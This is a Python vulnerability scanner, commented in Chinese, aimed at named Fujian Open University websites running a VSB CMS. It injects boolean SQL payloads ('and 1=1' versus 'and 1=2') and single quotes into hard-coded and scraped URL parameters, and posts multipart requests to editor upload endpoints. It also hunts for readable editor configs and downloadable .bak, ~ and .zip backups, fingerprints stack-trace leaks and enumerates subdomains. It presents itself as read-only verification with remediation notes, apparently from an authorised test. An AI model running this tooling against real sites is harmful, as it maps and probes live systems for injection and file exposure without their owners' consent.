#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
30_deep_verify.py  定向深挖（第二批）
=====================================
只做只读验证：参数化布尔对照、上传点存在性、配置与源码派生、错误回显。
不写入任何文件，不发起爆破，不做时间盲注。

覆盖（按实战数据设计）：
  D1  VSB 参数注入   wbnewsid / wbtreeid / method / query / afc / recordcode / oid
  D2  dynclicks.jsp  点击统计接口（200 但 0 字节，经典注入面）
  D3  编辑器上传点   /system/resource/smalledit/ 下的上传处理
  D4  编辑器配置     config.jsp / upload.jsp 等
  D5  源码与备份派生 对已确认 200 的路径派生 .bak / ~ / .zip
  D6  子域扩展       从首页提取外链子域，与本地清单合并
  D7  错误回显       畸形参数触发 5xx，看是否泄露堆栈与物理路径

用法：
  python 30_deep_verify.py --targets www.fjou.cn --ports 443 --qps 1
  python 30_deep_verify.py --targets www.fjou.cn,www.fjrtvu.cn --samples 3 --qps 1
"""

import argparse
import importlib.util
import json
import os
import re
import sys
import threading
import time
import urllib.parse

HERE = os.path.dirname(os.path.abspath(__file__))
VERSION = "1.0"
LEVEL_CN = {"critical": "严重", "high": "高危", "medium": "中危", "low": "低危", "info": "信息"}


def load_base():
    spec = importlib.util.spec_from_file_location("recon_base", os.path.join(HERE, "10_recon.py"))
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


BASE = load_base()
HttpClient = BASE.HttpClient
Logger = BASE.Logger
try:
    from ui import UI
except Exception:
    UI = None


INJECT_POINTS = [
    ("/con_g.jsp?urltype=news.NewsContentUrl&wbtreeid=1327&wbnewsid={p}",
     "wbnewsid", "14257", "新闻 ID（数字型）"),
    ("/con_g.jsp?urltype=news.NewsContentUrl&wbtreeid={p}&wbnewsid=14257",
     "wbtreeid", "1327", "栏目 ID（数字型）"),
    ("/con_g.jsp?urltype=news.NewsContentUrl&wbtreeid=1327&wbnewsid=14257&method={p}",
     "method", "1", "method 参数"),
    ("/con_g.jsp?urltype=news.NewsContentUrl&wbtreeid=1327&wbnewsid=14257&query={p}",
     "query", "1", "query 参数"),
    ("/con_g.jsp?urltype=news.NewsContentUrl&wbtreeid=1327&wbnewsid=14257&afc={p}",
     "afc", "1", "afc 参数"),
    ("/con_g.jsp?urltype=news.NewsContentUrl&wbtreeid=1327&wbnewsid=14257&recordcode={p}",
     "recordcode", "1", "recordcode 参数"),
    ("/con_g.jsp?urltype=news.NewsContentUrl&wbtreeid=1327&wbnewsid=14257&oid={p}",
     "oid", "1", "oid 参数"),
    ("/hytg.jsp?urltype=tree.TreeTempUrl&wbtreeid={p}", "wbtreeid", "1121", "投稿栏目 ID"),
    ("/copy_1_ldxx-tj.jsp?urltype=leadermail.LeaderMailsAddUrl&wbtreeid={p}",
     "wbtreeid", "1081", "领导信箱栏目 ID"),
    ("/zsjh1216.jsp?urltype=tree.TreeTempUrl&wbtreeid={p}", "wbtreeid", "1498", "专区栏目 ID"),
    ("/system/resource/code/news/click/dynclicks.jsp?id={p}", "id", "1", "点击统计 id"),
    ("/system/resource/code/news/click/dynclicks.jsp?wbnewsid={p}", "wbnewsid", "14257", "点击统计新闻 ID"),
    ("/system/resource/code/news/click/dynclicks.jsp?newsid={p}", "newsid", "14257", "点击统计 newsid"),
]

UPLOAD_PATHS = [
    "/system/resource/smalledit/upload.jsp",
    "/system/resource/smalledit/fileupload.jsp",
    "/system/resource/smalledit/uploadfile.jsp",
    "/system/resource/smalledit/savefile.jsp",
    "/system/resource/smalledit/uploadimage.jsp",
    "/system/resource/code/upload.jsp",
    "/system/resource/code/fileupload.jsp",
]

EDITOR_PATHS = [
    "/system/resource/smalledit/config.jsp",
    "/system/resource/smalledit/config.js",
    "/system/resource/smalledit/uploadconfig.jsp",
    "/system/resource/smalledit/lang/zh-cn.js",
    "/system/resource/smalledit/dialog.jsp",
]

DERIVE_BASES = [
    "/hytg_login.jsp",
    "/con_g.jsp",
    "/system/resource/smalledit/smalledit.htm",
    "/system/resource/code/news/click/dynclicks.jsp",
]
DERIVE_SUFFIX = [".bak", ".BAK", "~", ".jsp.bak", ".txt", ".zip"]

STACK_MARKERS = ["java.lang.", "javax.servlet", "org.apache.", "SQLException",
                 "at com.", "at org.", "Caused by:", "WebSphere", "Tomcat", "weblogic"]

NUM_TRUE = " and 1=1"
NUM_FALSE = " and 1=2"


def stable(samples, tol=0.02):
    """一组采样是否稳定：极差不超过均值的 tol。"""
    vals = [v for v in samples if v is not None and v >= 0]
    if len(vals) < 2:
        return False
    hi, lo = max(vals), min(vals)
    if hi == lo:
        return True
    return (hi - lo) <= max(8, int(hi * tol))


def judge_boolean(t_samples, f_samples, min_abs=24, min_ratio=0.03):
    """判断「恒真」与「恒假」两组响应是否稳定分离。返回 (verdict, detail)。"""
    if not t_samples or not f_samples:
        return "none", "采样不足"
    if any(v is None or v < 0 for v in list(t_samples) + list(f_samples)):
        return "none", "存在超时或连接失败"
    t_avg = sum(t_samples) / float(len(t_samples))
    f_avg = sum(f_samples) / float(len(f_samples))
    diff = abs(t_avg - f_avg)
    base = max(t_avg, f_avg, 1.0)
    detail = "真=%s 假=%s 差=%.0f" % (list(t_samples), list(f_samples), diff)
    if diff >= min_abs and diff / base >= min_ratio and stable(t_samples) and stable(f_samples):
        return "high", detail
    if diff >= min_abs and (stable(t_samples) or stable(f_samples)):
        return "medium", detail + "（单侧稳定，需复采）"
    return "none", detail


def judge_error(resp):
    """5xx 且回显堆栈 → 错误信息泄露。返回 (level, evidence) 或 None。"""
    if resp.status < 500:
        return None
    text = resp.text[:6000]
    hits = [m for m in STACK_MARKERS if m in text]
    if hits:
        return "high", "HTTP %d，回显 %s" % (resp.status, ", ".join(hits[:3]))
    return "medium", "HTTP %d（无堆栈关键字）" % resp.status


class DeepVerify(object):
    def __init__(self, args, log):
        self.args = args
        self.log = log
        self.client = HttpClient(timeout=args.timeout, qps=args.qps,
                                 proxy=args.proxy, retry=0)
        self.ui = UI(color=False if args.no_color else None) if UI else None
        self.findings = []
        self.records = {"injection": [], "upload": [], "editor": [], "derive": [],
                        "subdomains": [], "errors": []}
        self.breakers = {}
        self.fail_streak = 0
        self.aborted = False
        self.lock = threading.Lock()
        self.evidence_dir = os.path.join(args.outdir, "evidence")
        os.makedirs(self.evidence_dir, exist_ok=True)

    def scheme(self, port):
        return "https" if port in (443, 8443) else "http"

    def save_evidence(self, name, content):
        safe = re.sub(r"[^\w\.\-]", "_", name)[:120]
        path = os.path.join(self.evidence_dir, safe)
        try:
            with open(path, "wb") as fh:
                fh.write(content if isinstance(content, bytes) else content.encode("utf-8", "replace"))
            return safe
        except Exception:
            return ""

    def add(self, level, title, target, evidence, confidence, verify, fix, module):
        item = {"level": level, "level_cn": LEVEL_CN.get(level, level), "title": title,
                "target": target, "evidence": evidence, "confidence": confidence,
                "verify": verify, "fix": fix, "module": module}
        with self.lock:
            self.findings.append(item)
        if self.ui is not None:
            self.ui.hit(level, title, target)
        self.log.log("  [%s] %s <- %s" % (LEVEL_CN.get(level, level), title, target))

    def tripped(self, target, port):
        return bool(self.breakers.get("%s:%d" % (target, port), {}).get("tripped"))

    def track(self, target, port, resp):
        key = "%s:%d" % (target, port)
        st = self.breakers.setdefault(key, {"timeouts": 0, "tripped": False})
        if resp.status == 0:
            st["timeouts"] += 1
        else:
            st["timeouts"] = 0
        if st["timeouts"] >= self.args.max_timeouts and not st["tripped"]:
            st["tripped"] = True
            self.log.log("  [熔断] %s 连续 %d 次超时，停止后续探测" % (key, st["timeouts"]))
            if self.ui is not None:
                self.ui.warn("%s 连续超时，判定被限速/封禁，跳过剩余探测" % key)
        return st["tripped"]

    def get(self, target, port, path):
        if self.aborted:
            return None
        if self.tripped(target, port):
            return None
        resp = self.client.request(self.scheme(port), target, path, port=port,
                                   force_ip=self.args.force_ip, retry=0)
        if resp.status == 0:
            self.fail_streak += 1
            if self.fail_streak >= self.args.fail_threshold:
                self.aborted = True
                self.log.log("  连续 %d 次不可达，判定目标不可及，中止" % self.fail_streak)
                if self.ui is not None:
                    self.ui.err("目标连续不可达，本轮深挖中止")
        else:
            self.fail_streak = 0
        self.track(target, port, resp)
        return resp

    def sample(self, target, port, path, times):
        out = []
        for _ in range(times):
            resp = self.get(target, port, path)
            out.append(None if resp is None else (resp.length if resp.status else -1))
        return out

    def discover(self, target, port):
        """从首页真实链接里提取带数字参数的 .jsp 入口，作为注入模板。
        硬编码栏目号在改版站点上会全变 404，用站点自己的链接才打得准。"""
        resp = self.get(target, port, "/")
        if resp is None or not resp.status:
            return []
        text = resp.text
        raw_links = re.findall(r"""["']([^"']*?\.jsp\?[^"']+)["']""", text)
        points = []
        seen = set()
        for raw in raw_links:
            raw = urllib.parse.unquote(raw.replace("&amp;", "&"))
            if raw.startswith("http"):
                parts = raw.split("/", 3)
                raw = "/" + (parts[3] if len(parts) > 3 else "")
            if not raw.startswith("/"):
                raw = "/" + raw.lstrip("./")
            path, _, query = raw.partition("?")
            if not query:
                continue
            params = urllib.parse.parse_qsl(query, keep_blank_values=True)
            for name, val in params:
                if not val.strip().isdigit():
                    continue
                key = (path, name)
                if key in seen:
                    continue
                seen.add(key)
                tmpl = path + "?" + "&".join(
                    "%s=%s" % (k, "{p}" if k == name else urllib.parse.quote(v, safe=""))
                    for k, v in params)
                points.append((tmpl, name, val.strip(), "首页链接参数"))
        self.log.log("  发现 %d 个真实注入点" % len(points))
        return points

    def scan_injection(self, target, port):
        found = self.discover(target, port)
        points = (found or INJECT_POINTS)[: self.args.max_points]
        if self.ui is not None and found:
            self.ui.note("使用首页真实链接：%d 个注入点" % len(points))
        total = len(points)
        for idx, (tmpl, param, base_val, note) in enumerate(points, 1):
            if self.tripped(target, port):
                break
            if self.ui is not None:
                self.ui.progress(idx - 1, total, "%s %s" % (param, note))
            enc = lambda v: urllib.parse.quote(v, safe="=")
            t_s = self.sample(target, port, tmpl.replace("{p}", enc(base_val + NUM_TRUE)),
                              self.args.samples)
            f_s = self.sample(target, port, tmpl.replace("{p}", enc(base_val + NUM_FALSE)),
                              self.args.samples)
            verdict, detail = judge_boolean(t_s, f_s)
            self.records["injection"].append({"target": target, "port": port, "param": param,
                                              "note": note, "true_samples": t_s,
                                              "false_samples": f_s, "verdict": verdict,
                                              "detail": detail})
            if verdict == "high":
                self.add("high", "疑似 SQL 注入（布尔型 %s 参数）" % param,
                         "%s:%d" % (target, port), "%s；%s" % (note, detail), "verified",
                         "换 3 组基数（and 3=3 / and 3=4）复采，确认差异随条件变化；"
                         "时间盲注需另开窗口",
                         "参数化查询或整型强转；WAF 补布尔与注释变体规则", "D1")
            elif verdict == "medium":
                self.add("medium", "参数响应差异可疑（%s）" % param,
                         "%s:%d" % (target, port), "%s；%s" % (note, detail), "inferred",
                         "采样次数提到 5 次，排除缓存与随机内容", "统一参数校验与错误处理", "D1")

            q_resp = self.get(target, port, tmpl.replace("{p}", enc(base_val + "'")))
            if q_resp is not None and q_resp.status:
                err = judge_error(q_resp)
                if err:
                    level, ev = err
                    saved = self.save_evidence("inj_%s_%s_%d.html" % (
                        target.replace(".", "_"), param, q_resp.status), q_resp.body)
                    self.add(level, "单引号触发异常回显（%s 参数）" % param,
                             "%s:%d" % (target, port), "%s；证据 %s" % (ev, saved or "未保存"),
                             "verified" if level == "high" else "inferred",
                             "确认异常来自数据库层；换不同引号与括号交叉验证",
                             "关闭错误堆栈；参数化查询；统一异常页", "D2")
                elif base_val.isdigit() and q_resp.status == 200:
                    self.log.log("    %s=%s' 仍返回 200，记录待复核" % (param, base_val))
        if self.ui is not None:
            self.ui.progress(total, total, "注入点扫描完成")

    def scan_upload(self, target, port):
        total = len(UPLOAD_PATHS)
        boundary = "----kaida%d" % int(time.time())
        body = ("--%s\r\nContent-Disposition: form-data; name=\"file\"; filename=\"\"\r\n"
                "Content-Type: application/octet-stream\r\n\r\n\r\n--%s--\r\n"
                % (boundary, boundary)).encode("utf-8")
        headers = {"Content-Type": "multipart/form-data; boundary=%s" % boundary,
                   "Content-Length": str(len(body))}
        for idx, path in enumerate(UPLOAD_PATHS, 1):
            if self.tripped(target, port):
                break
            if self.ui is not None:
                self.ui.progress(idx - 1, total, "上传点 %s" % path.split("/")[-1])
            resp = self.get(target, port, path)
            if resp is None:
                continue
            self.records["upload"].append({"target": target, "port": port, "path": path,
                                           "get_status": resp.status, "get_length": resp.length})
            if resp.status in (200, 405, 500):
                saved = self.save_evidence("upload_%s_%d.html" % (
                    target.replace(".", "_"), port), resp.body) if resp.body else ""
                err = judge_error(resp)
                if err and err[0] == "high":
                    self.add("high", "上传接口异常回显（%s）" % path,
                             "%s:%d%s" % (target, port, path),
                             "%s；证据 %s" % (err[1], saved or "未保存"), "verified",
                             "确认接口是否接受 multipart 且无鉴权；真文件测试留到授权窗口",
                             "上传接口加会话与权限校验；白名单后缀；上传目录禁脚本执行", "D3")
                else:
                    self.add("medium", "编辑器上传接口对外可达（%s）" % path,
                             "%s:%d%s" % (target, port, path),
                             "GET 返回 %d，长度 %d" % (resp.status, resp.length), "inferred",
                             "空 multipart 观察响应；合法图片落地测试需授权窗口",
                             "确认是否需要登录；无鉴权即高危，需立即收敛", "D3")
            p_resp = self.client.request(self.scheme(port), target, path, port=port,
                                         headers=headers, method="POST", body=body,
                                         force_ip=self.args.force_ip, retry=0)
            self.track(target, port, p_resp)
            self.records["upload"].append({"target": target, "port": port, "path": path,
                                           "post_status": p_resp.status,
                                           "post_length": p_resp.length})
            self.log.log("    POST %s -> %d len=%d" % (path, p_resp.status, p_resp.length))
        if self.ui is not None:
            self.ui.progress(total, total, "上传点探测完成")

    def scan_editor(self, target, port):
        for path in EDITOR_PATHS:
            if self.tripped(target, port):
                break
            resp = self.get(target, port, path)
            if resp is None:
                continue
            hit = resp.status in (200, 206) and resp.length > 0
            self.records["editor"].append({"target": target, "port": port, "path": path,
                                           "status": resp.status, "length": resp.length,
                                           "hit": hit})
            if hit:
                saved = self.save_evidence("editor_%s_%s" % (
                    target.replace(".", "_"), path.strip("/").replace("/", "_")), resp.body)
                self.add("medium", "编辑器配置可读: %s" % path,
                         "%s:%d%s" % (target, port, path),
                         "HTTP %d，长度 %d，证据 %s" % (resp.status, resp.length, saved or "未保存"),
                         "verified", "确认配置含上传白名单、存储路径、账号信息",
                         "配置移出 Web 目录或加鉴权", "D4")

    def scan_derive(self, target, port):
        total = len(DERIVE_BASES) * len(DERIVE_SUFFIX)
        step = 0
        for base in DERIVE_BASES:
            for suf in DERIVE_SUFFIX:
                if self.tripped(target, port):
                    break
                step += 1
                if self.ui is not None:
                    self.ui.progress(step - 1, total, "%s%s" % (base.split("/")[-1], suf))
                path = base + suf
                resp = self.get(target, port, path)
                if resp is None:
                    continue
                hit = resp.status in (200, 206) and resp.length > 0
                self.records["derive"].append({"target": target, "port": port, "path": path,
                                               "status": resp.status, "length": resp.length,
                                               "hit": hit})
                if hit:
                    saved = self.save_evidence("derive_%s_%s" % (
                        target.replace(".", "_"), re.sub(r"[^\w\.\-]", "_", path)), resp.body)
                    level = "high" if suf.endswith((".bak", ".zip", "~")) else "medium"
                    self.add(level, "源文件/备份可下载: %s" % path,
                             "%s:%d%s" % (target, port, path),
                             "HTTP %d，长度 %d，证据 %s" % (resp.status, resp.length, saved or "未保存"),
                             "verified", "打开确认是否含源码、数据库导出或配置凭据",
                             "删除备份；Web 目录只保留运行文件；关闭目录浏览", "D5")
        if self.ui is not None:
            self.ui.progress(total, total, "派生扫描完成")

    def scan_subdomains(self, target, port):
        resp = self.get(target, port, "/")
        if resp is None or not resp.status:
            return
        text = resp.text
        own = set(re.findall(
            r"([a-z0-9\-]+\.(?:fjou\.cn|fjou\.edu\.cn|fjrtvu\.cn|fjrtvu\.edu\.cn))", text, re.I))
        own = {h.lower() for h in own if not h.lower().startswith("www.")}
        merged = sorted(own)
        self.records["subdomains"] = [{"target": target, "port": port, "hosts": merged,
                                       "total": len(merged)}]
        known = set()
        list_path = os.path.join(HERE, "assets", "subdomains.txt")
        if os.path.exists(list_path):
            for line in open(list_path, encoding="utf-8", errors="replace"):
                line = line.strip().lower()
                if line and not line.startswith("#"):
                    known.add(line.split()[0])
        fresh = [h for h in merged if h not in known]
        self.log.log("  首页提到 %d 个子域，其中 %d 个不在本地清单" % (len(merged), len(fresh)))
        if fresh:
            try:
                with open(list_path, "a", encoding="utf-8") as fh:
                    fh.write("\n# D5 首页发现 %s\n" % time.strftime("%Y-%m-%d"))
                    for h in fresh:
                        fh.write(h + "\n")
            except Exception:
                pass
            self.add("medium", "首页泄露 %d 个未登记子域（新增资产面）" % len(fresh), target,
                     "样例: %s" % ", ".join(fresh[:10]), "verified",
                     "逐个确认归属与开放状态；闲置的建议下线",
                     "清理模板内部链接；建立子域台账并纳入巡检", "D6")
        if merged:
            self.add("low", "首页外链子域可直接枚举（%d 个）" % len(merged), target,
                     "样例: %s" % ", ".join(merged[:8]), "verified",
                     "作为下一轮被动与主动的输入清单",
                     "外链统一走门户域名，减少资产暴露", "D6")

    def run(self):
        stages = [("D1", "参数注入对照", self.scan_injection),
                  ("D2", "上传点探测", self.scan_upload),
                  ("D3", "编辑器配置", self.scan_editor),
                  ("D4", "源码与备份派生", self.scan_derive),
                  ("D5", "子域扩展", self.scan_subdomains)]
        if self.ui is not None:
            self.ui.header("开大定向深挖 v%s" % VERSION, "只读验证",
                           "注入点 %d · 上传点 %d · 派生 %d"
                           % (len(INJECT_POINTS), len(UPLOAD_PATHS),
                              len(DERIVE_BASES) * len(DERIVE_SUFFIX)))
        total = len(stages)
        for idx, (code, name, fn) in enumerate(stages, 1):
            if self.ui is not None:
                self.ui.stage(idx, total, code, name, "")
            t0 = time.time()
            before = len(self.findings)
            for target in self.args.targets:
                for port in self.args.ports:
                    if self.tripped(target, port):
                        continue
                    try:
                        fn(target, port)
                    except Exception as exc:
                        self.log.log("  %s 异常: %s" % (name, exc))
            if self.ui is not None:
                self.ui.stage_done(len(self.findings) - before,
                                   "用时 %.1fs" % (time.time() - t0))
        return self.findings

    def payload(self, stamp):
        return {"script": "30_deep_verify", "version": VERSION, "stamp": stamp,
                "generated_at": time.strftime("%Y-%m-%d %H:%M:%S"),
                "args": {"targets": self.args.targets, "ports": self.args.ports,
                         "mode": "deep", "qps": self.args.qps,
                         "samples": self.args.samples},
                "stats": self.client.stats,
                "findings": self.findings,
                "records": self.records}

    def write_outputs(self, stamp):
        reports = os.path.join(self.args.outdir, "reports")
        os.makedirs(reports, exist_ok=True)
        payload = self.payload(stamp)
        json_path = os.path.join(reports, "deep_%s.json" % stamp)
        with open(json_path, "w", encoding="utf-8") as fh:
            json.dump(payload, fh, ensure_ascii=False, indent=2)
        md_path = os.path.join(reports, "deep_summary_%s.md" % stamp)
        lines = ["# 定向深挖摘要（%s）" % stamp, "",
                 "- 脚本: 30_deep_verify v%s" % VERSION,
                 "- 目标: %s" % ", ".join(self.args.targets),
                 "- 端口: %s" % ",".join(str(p) for p in self.args.ports),
                 "- 请求/失败: %d / %d" % (self.client.stats["requests"], self.client.stats["errors"]),
                 "- 发现: %d 条" % len(self.findings), ""]
        for lv in ("critical", "high", "medium", "low", "info"):
            group = [f for f in self.findings if f["level"] == lv]
            if not group:
                continue
            lines.append("## %s（%d 条）" % (LEVEL_CN[lv], len(group)))
            lines.append("")
            for f in group:
                lines.append("### %s" % f["title"])
                lines.append("")
                lines.append("- 目标: `%s`" % f["target"])
                lines.append("- 判定: %s" % f["confidence"])
                lines.append("- 证据: %s" % f["evidence"])
                lines.append("- 复核: %s" % f["verify"])
                lines.append("- 修复: %s" % f["fix"])
                lines.append("- 模块: %s" % f["module"])
                lines.append("")
        with open(md_path, "w", encoding="utf-8-sig", newline="\n") as fh:
            fh.write("\n".join(lines))
        return json_path, md_path


def parse_args(argv):
    p = argparse.ArgumentParser(description="开大定向深挖（只读）")
    p.add_argument("--targets", default="www.fjou.cn")
    p.add_argument("--ports", default="443")
    p.add_argument("--qps", type=float, default=1.0)
    p.add_argument("--timeout", type=float, default=12.0)
    p.add_argument("--samples", type=int, default=3)
    p.add_argument("--max-points", type=int, default=len(INJECT_POINTS))
    p.add_argument("--max-timeouts", type=int, default=8)
    p.add_argument("--fail-threshold", type=int, default=3,
                   help="连续不可达多少次中止本轮，默认 3")
    p.add_argument("--proxy", default=None)
    p.add_argument("--force-ip", default=None)
    p.add_argument("--outdir", default=HERE)
    p.add_argument("--no-color", action="store_true")
    p.add_argument("--dry-run", action="store_true")
    a = p.parse_args(argv)
    a.targets = [t.strip() for t in str(a.targets).split(",") if t.strip()]
    if isinstance(a.ports, str):
        a.ports = [int(x) for x in a.ports.replace(" ", "").split(",") if x]
    return a


def main(argv=None):
    args = parse_args(argv if argv is not None else sys.argv[1:])
    stamp = time.strftime("%Y%m%d_%H%M%S")
    os.makedirs(os.path.join(args.outdir, "logs"), exist_ok=True)
    log = Logger(os.path.join(args.outdir, "logs", "deep_%s.log" % stamp), echo=False)
    dv = DeepVerify(args, log)
    if args.dry_run:
        if dv.ui is not None:
            dv.ui.header("开大定向深挖 v%s（演练）" % VERSION, "只读验证", "不会发出任何请求")
            for i, (code, name) in enumerate([("D1", "参数注入对照"), ("D2", "上传点探测"),
                                              ("D3", "编辑器配置"), ("D4", "源码与备份派生"),
                                              ("D5", "子域扩展")], 1):
                dv.ui.w("  %d. %-4s %s" % (i, code, name))
            dv.ui.ok("注入点 %d · 上传点 %d · 派生 %d"
                     % (len(INJECT_POINTS), len(UPLOAD_PATHS),
                        len(DERIVE_BASES) * len(DERIVE_SUFFIX)))
        log.close()
        return 0
    t0 = time.time()
    dv.run()
    json_path, md_path = dv.write_outputs(stamp)
    counts = {}
    for f in dv.findings:
        counts[f["level"]] = counts.get(f["level"], 0) + 1
    if dv.ui is not None:
        rows = [(LEVEL_CN[lv], counts.get(lv, 0), lv) for lv in
                ("critical", "high", "medium", "low", "info")]
        dv.ui.summary(rows, "定向深挖汇总")
        dv.ui.done(time.time() - t0, "请求 %d · 失败 %d"
                   % (dv.client.stats["requests"], dv.client.stats["errors"]))
    print("")
    print("报告已生成：")
    print("  %s" % json_path)
    print("  %s" % md_path)
    print("下一步：python 20_analyze.py 生成可视化报告")
    log.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())